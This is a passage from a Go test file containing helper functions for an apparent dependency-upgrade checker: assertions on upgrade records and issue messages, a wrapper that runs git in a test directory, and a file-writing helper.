	})
}

func assertUpgrade(t *testing.T, got Upgrade, ecosystem string, pkg string, current string, candidate string) {
	t.Helper()
	if got.Ecosystem != ecosystem || got.Package != pkg || got.CurrentVersion != current || got.CandidateVersion != candidate {
		t.Fatalf("upgrade = %#v, want (%s, %s, %s -> %s)", got, ecosystem, pkg, current, candidate)
	}
}

func assertIssueContains(t *testing.T, issues []Issue, substr string) {
	t.Helper()
	for _, issue := range issues {
		if strings.Contains(issue.Message, substr) {
			return
		}
	}
	t.Fatalf("issues = %#v, want an issue containing %q", issues, substr)
}

func runGit(t *testing.T, dir string, args ...string) string {
	t.Helper()
	cmd := exec.Command("git", append([]string{"-C", dir}, args...)...)
	output, err := cmd.CombinedOutput()
	if err != nil {
		t.Fatalf("git %v error = %v\n%s", args, err, output)
	}
	return string(output)
}

func writeFile(t *testing.T, path string, contents string) {
	t.Helper()
	if err := os.MkdirAll(filepath.Dir(path), 0o755); err != nil {
		t.Fatalf("MkdirAll(%q) error = %v", path, err)
	}
	if err := os.WriteFile(path, []byte(contents), 0o644); err != nil {
		t.Fatalf("WriteFile(%q) error = %v", path, err)
	}
}
